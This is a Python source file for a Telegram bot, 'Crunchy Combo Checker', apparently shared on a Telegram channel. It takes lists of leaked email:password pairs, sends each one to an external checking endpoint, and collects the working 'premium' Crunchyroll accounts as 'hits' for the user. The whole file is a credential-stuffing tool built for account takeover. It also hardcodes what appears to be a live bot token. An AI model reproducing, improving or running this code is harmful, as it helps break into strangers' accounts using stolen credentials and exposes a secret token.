import telebot
import aiohttp
import asyncio
import random
import json
from telebot.async_telebot import AsyncTeleBot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import os

# replace with yo bot token from @botfather
bot_token = '7106281117:AAHgphH8rAEYyhJZ-ZK0tLeBYmVxuVahRCM'
bot = AsyncTeleBot(bot_token)

user_data = {}

all_user_ids = set()

admin = [1667886379]  # add ur userID

directory = 'data_files/' # all data saved here

if not os.path.exists(directory):
    os.makedirs(directory)

hitsbyuser_file = os.path.join(directory, 'hitsbyuser.txt') # Remove this function if you want

if not os.path.exists(hitsbyuser_file):
    with open(hitsbyuser_file, 'w') as f:
        json.dump({}, f)  # Initialize with an empty JSON object

def load_secret_keys():
    """Load secret keys from hitsbyuser.txt."""
    with open(hitsbyuser_file, 'r') as f:
        try:
            data = json.load(f)
            return data
        except json.JSONDecodeError:
            return {}

def save_secret_key(user_id, secret_key):
    """Save a user's secret key to hitsbyuser.txt."""
    data = load_secret_keys()
    data[str(user_id)] = secret_key
    with open(hitsbyuser_file, 'w') as f:
        json.dump(data, f)

def generate_secret_key(user_id):
    """Generate a secret key in the format OMEN-{USERID}-<4_DIGIT_RANDOM>."""
    random_digits = f"{random.randint(1000, 9999)}"
    return f"OMEN-{user_id}-{random_digits}"

async def update_inline_keyboard(chat_id, message_id, user_id):
    """Update the inline keyboard with the latest statistics."""
    data = user_data.get(user_id, {'total': 0, 'premium': 0, 'bad': 0, 'checked': 0})
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton(f"📦 Total Input: {data['total']}", callback_data='total'),
        InlineKeyboardButton(f"⚜️ Premium: {data['premium']}", callback_data='premium'),
        InlineKeyboardButton(f"🚫 Bad: {data['bad']}", callback_data='bad'),
        InlineKeyboardButton(f"✅ Total Checked: {data['checked']}", callback_data='checked')
    )
    await bot.edit_message_reply_markup(chat_id=chat_id, message_id=message_id, reply_markup=markup)

@bot.message_handler(commands=['start'])
async def send_welcome(message):
    """Handle the /start command."""
    text = '𓆩 𝑴𝑹 𝑶𝑴𝑬𝑵 ✘𝑫 𓆪 | ✖️!'
    url = f'tg://user?id={message.from_user.id}'

    formatted_message = (
        "━━━━━━━━━━━━━━━━━━\n"
        f'<b>[<a href="{url}">🝀</a>] 𝐃𝐞𝐯 : <a href="{url}">{text}</a></b>\n'
        "━━━━━━━━━━━━━━━━━━"
    )

    all_user_ids.add(message.from_user.id)

    welcome_text = (
        "✨ 𝖶𝖾𝗅𝖼𝗈𝗆𝖾 𝗍𝗈 𝖢𝗋𝗎𝗇𝖼𝗁𝗒 𝖢𝗈𝗆𝖻𝗈𝖼 𝖢𝗁𝖾𝖼𝗄𝖾𝗋! ✨\n\n"
        "📥 𝖲𝖾𝗇𝖽 𝗆𝖾 𝖺 𝖼𝗈𝗆𝖻𝗈 𝗂𝗇 𝗍𝗁𝖾 𝖿𝗈𝗋𝗆𝖺𝗍 [𝖾𝗆𝖺𝗂𝗅:𝗉𝖺𝗌𝗌𝗐𝗈𝗋𝖽\n\n"
        "🔍 𝖴𝗌𝖾 /𝖼𝗋𝗎𝗇𝖼𝗁𝗒 𝖿𝗈𝗋 𝖲𝗂𝗇𝗀𝗅𝖾/𝖬𝗎𝗅𝗍𝗂𝗉𝗅𝖾 𝖢𝗁𝖾𝖼𝗄𝗂𝗇𝗀.\n\n"
        f"{formatted_message}"
    )

    await bot.send_message(
        message.chat.id,
        welcome_text,
        parse_mode="HTML"
    )

@bot.message_handler(commands=['crunchy'])
async def handle_crunchy(message):
    """Handle the /crunchy command with email:password pairs."""
    if len(message.text.split()) < 2:
        await bot.reply_to(message, "⚠️ 𝖯𝗅𝖾𝖺𝗌𝖾 𝗉𝗋𝗈𝗏𝗂𝖽𝖾 𝖾𝗆𝖺𝗂𝗅:𝗉𝖺𝗌𝗌𝗐𝗈𝗋𝖽 𝗉𝖺𝗂𝗋𝗌 𝗌𝖾𝗉𝖺𝗋𝖺𝗍𝖾𝖽 𝖻𝗒 𝗇𝖾𝗐 𝗅𝗂𝗇𝖾𝗌.")
        return
    email_pass_pairs = message.text[len('/crunchy '):].strip().splitlines()
    await process_pairs(message, email_pass_pairs)

@bot.message_handler(commands=['gethits'])
async def handle_gethits(message):
    """Handle the /gethits command to retrieve premium hits using the secret key."""
    try:
        _, provided_key = message.text.split()
    except ValueError:
        await bot.reply_to(message, "ℹ️ 𝖴𝗌𝖺𝗀𝖾: '/gethits' <secret_key>")
        return

    user_id = message.from_user.id
    stored_keys = load_secret_keys()
    stored_key = stored_keys.get(str(user_id))

    if not stored_key:
        await bot.reply_to(message, "ℹ️ 𝖭𝗈 𝗌𝖾𝖼𝗋𝖾𝗍 𝗄𝖾𝗒 𝖿𝗈𝗎𝗇𝖽 𝖿𝗈𝗋 𝗒𝗈𝗎𝗋 𝖺𝖼𝖼𝗈𝗎𝗇𝗍. 𝖯𝗅𝖾𝖺𝗌𝖾 𝗎𝗌𝖾 /𝖼𝗋𝗎𝗇𝖼𝗁𝗒 𝗍𝗈 𝗌𝗎𝖻𝗆𝗂𝗍 𝗒𝗈𝗎𝗋 𝖼𝗈𝗆𝖻𝗈𝗌.")
        return

    if provided_key != stored_key:
        await bot.reply_to(message, "🚫 𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘀𝗲𝗰𝗿𝗲𝘁 𝗸𝗲𝘆.")
        return

    premium_file = os.path.join(directory, f"premium_{user_id}.txt")
    if os.path.exists(premium_file):
        await bot.send_document(
            message.chat.id,
            open(premium_file, 'rb'),
            caption="🥳𝘠𝘰𝘶𝘳 𝘗𝘳𝘦𝘮𝘪𝘶𝘮 𝘏𝘪𝘵𝘴."
        )
    else:
        await bot.reply_to(message, "ℹ️ 𝖭𝗈 𝗉𝗋𝖾𝗆𝗂𝗎𝗆 𝗁𝗂𝗍𝗌 𝖿𝗈𝗎𝗇𝖽 𝖿𝗈𝗋 𝗒𝗈𝗎𝗋 𝖺𝖼𝖼𝗈𝗎𝗇𝗍")

@bot.message_handler(commands=['broadcast'])
async def handle_broadcast(message):
    """Handle the /broadcast command to send messages to all users (admin only)."""
    if message.from_user.id not in admin:
        await bot.reply_to(message, "🚫 𝗬𝗼𝘂 𝗮𝗿𝗲 𝗻𝗼𝘁 𝗮𝘂𝘁𝗵𝗼𝗿𝗶𝘇𝗲𝗱 𝘁𝗼 𝘂𝘀𝗲 𝘁𝗵𝗶𝘀 𝗰𝗼𝗺𝗺𝗮𝗻𝗱.")
        return

    if not message.reply_to_message and len(message.text.split()) < 2:
        await bot.reply_to(message, "⚠️ Please provide a message to broadcast or reply to a message to forward.")
        return

    if message.reply_to_message:
        broadcast_message = message.reply_to_message
    else:
        broadcast_message = message.text[len('/broadcast '):].strip()

    success = 0
    fail = 0

    for user_id in all_user_ids:
        try:
            if isinstance(broadcast_message, str):
                await bot.send_message(user_id, broadcast_message)
            else:
                await bot.forward_message(user_id, message.chat.id, broadcast_message.message_id)
            success += 1
        except Exception as e:
            print(f"Failed to send message to user {user_id}: {e}")
            fail += 1

    await bot.reply_to(
        message,
        f"📢 𝖡𝗋𝗈𝖺𝖽𝖼𝖺𝗌𝗍 𝖲𝖾𝗇𝗍:\n✅ 𝖲𝗎𝖼𝖼𝖾𝗌𝗌𝖿𝗎𝗅𝗅: {success}\n❌ 𝖥𝖺𝗂𝗅𝖾𝗅: {fail}"
    )

@bot.message_handler(content_types=['document'])
async def handle_document(message):
    """Handle uploaded .txt files containing email:password pairs."""
    if not message.document.file_name.endswith('.txt'):
        await bot.reply_to(message, "⚠️ 𝖯𝗅𝖾𝖺𝗌𝖾 𝗎𝗉𝗅𝗈𝖺𝖽 𝖺 .𝗍𝗑𝗍 𝖿𝗂𝗅𝖾 𝖼𝗈𝗇𝗍𝖺𝗂𝗇𝗂𝗇𝗀 𝖾𝗆𝖺𝗂𝗅:𝗉𝖺𝗌𝗌𝗐𝗈𝗋𝖽 𝗉𝖺𝗂𝗋𝗌.")
        return
    try:
        file_info = await bot.get_file(message.document.file_id)
        downloaded_file = await bot.download_file(file_info.file_path)

        # Save the uploaded file to the local directory
        uploaded_file_path = os.path.join(directory, message.document.file_name)
        with open(uploaded_file_path, 'wb') as f:
            f.write(downloaded_file)

        # Read the file and process it
        with open(uploaded_file_path, 'r', encoding='utf-8') as f:
            email_pass_pairs = f.read().splitlines()

        await process_pairs(message, email_pass_pairs)

    except Exception as e:
        await bot.reply_to(message, f"⚠️ 𝖤𝗋𝗋𝗈𝗋 𝗉𝗋𝗈𝖼𝖾𝗌𝗌𝗂𝗇𝗀 𝗍𝗁𝖾 𝖿𝗂𝗅𝖾: {e}")

async def process_pairs(message, pairs):
    """Process email:password pairs asynchronously."""
    user_id = message.from_user.id
    user_data[user_id] = {'total': len(pairs), 'premium': 0, 'bad': 0, 'checked': 0}
    premium_pairs = []

    secret_key = generate_secret_key(user_id)
    save_secret_key(user_id, secret_key)

    sent_message = await bot.send_message(
        message.chat.id,
        "🛠 𝘗𝘳𝘰𝘤𝘦𝘴𝘴𝘪𝘯𝘨 𝘠𝘰𝘶𝘳 𝘊𝘰𝘮𝘣𝘰𝘴... 𝘗𝘭𝘦𝘢𝘴𝘦 𝘸𝘢𝘪𝘵...",
        parse_mode="Markdown"
    )
    message_id = sent_message.message_id

    async with aiohttp.ClientSession() as session:
        for pair in pairs:
            try:
                email, password = pair.split(':')
                url = f"{your_api_enpoint}" # Example! https://omendev.fo/crunchy.php?e={email}&{password}
                async with session.get(url) as response:
                    response_text = await response.text()

                response_text = response_text.strip().lower()

                if "premium" in response_text:
                    user_data[user_id]['premium'] += 1
                    premium_pairs.append(f"{email}:{password}")
                    await bot.send_message(
                        message.chat.id,
                        f"⚜️ Premium: {email}:{password}",
                        parse_mode="Markdown"
                    )
                else:
                    user_data[user_id]['bad'] += 1

                user_data[user_id]['checked'] += 1

                # Update the inline keyboard after each pair
                await update_inline_keyboard(message.chat.id, message_id, user_id)

            except ValueError:
                await bot.reply_to(message, f"⚠️ Invalid format for: `{pair}`. It should be `email:password`.", parse_mode="Markdown")
            except Exception as e:
                await bot.reply_to(message, f"⚠️ Error processing `{pair}`: {e}", parse_mode="Markdown")

    if premium_pairs:
        premium_file = os.path.join(directory, f"premium_{user_id}.txt")
        with open(premium_file, 'w', encoding='utf-8') as f:
            f.write("\n".join(premium_pairs))
        await bot.send_document(
            message.chat.id,
            open(premium_file, 'rb'),
            caption="⚜️Premium Combo:"
        )
    mention = message.from_user.username if message.from_user.username else message.from_user.first_name

    final_status = (
    f"» ━━━━━━━━»🝀«━━━━━━━━ «\n"
    "• \\[🝀\\] 𝖲𝗍𝖺𝗍𝗎𝗌: 𝖢𝗁𝖾𝖼𝗄𝖾𝖽 𝖠𝗅𝗅 ✅\n"
    f"• \\[🝀\\] 𝖲𝖾𝖼𝗋𝖾𝗍 𝖪𝖾𝗒: `{secret_key}`\n\n"
    "• \\[🝀\\] 𝖴𝗌𝖾 𝗍𝗁𝗂𝗌 𝗄𝖾𝗒 /gethits 𝗍𝗈 𝗀𝖾𝗍 𝗒𝗈𝗎𝗋 𝗉𝗋𝖾𝗆𝗂𝗎𝗆 𝗁𝗂𝗍𝗌\\.\n"
    f"• \\[🝀\\] Checked By: @{mention}\n"
    "» ━━━━━━━━»🝀«━━━━━━━━ «"
)

    await bot.send_message(message.chat.id, final_status, parse_mode="MarkdownV2")

@bot.callback_query_handler(func=lambda call: True)
async def handle_callback(call):
    """Handle callback queries from inline keyboards."""
    await bot.answer_callback_query(call.id, "𝖳𝗁𝗂𝗌 𝖿𝖾𝖺𝗍𝗎𝗋𝖾 𝗂𝗌 𝗎𝗇𝖽𝖾𝗋 𝖽𝖾𝗏𝖾𝗅𝗈𝗉𝗆𝖾𝗇𝗍.")

@bot.message_handler(func=lambda message: True)
async def handle_unknown(message):
    """Handle unknown commands."""
    await bot.reply_to(message, "ℹ️ 𝖴𝗇𝗄𝗇𝗈𝗐𝗇 𝖼𝗈𝗆𝗆𝖺𝗇𝖽. 𝖯𝗅𝖾𝖺𝗌𝖾 𝗎𝗌𝖾 '/start' 𝗍𝗈 𝗌𝖾𝖾 𝖺𝗏𝖺𝗂𝗅𝖺𝖻𝗅𝖾 𝖼𝗈𝗆𝗆𝖺𝗇𝖽𝗌.")

if __name__ == '__main__':
    try:
        print("Bot is running...")
        asyncio.run(bot.polling())
    except KeyboardInterrupt:
        print("Bot stopped by user.")
    except Exception as e:
        print(f"Bot encountered an error: {e}")

# Thank You. Please Give Credits
#--------------------------------
## t.me/Froxintor | t.me/Froxintor
## t.me/Froxintor | t.me/Froxintor
## t.me/Froxintor | t.me/Froxintor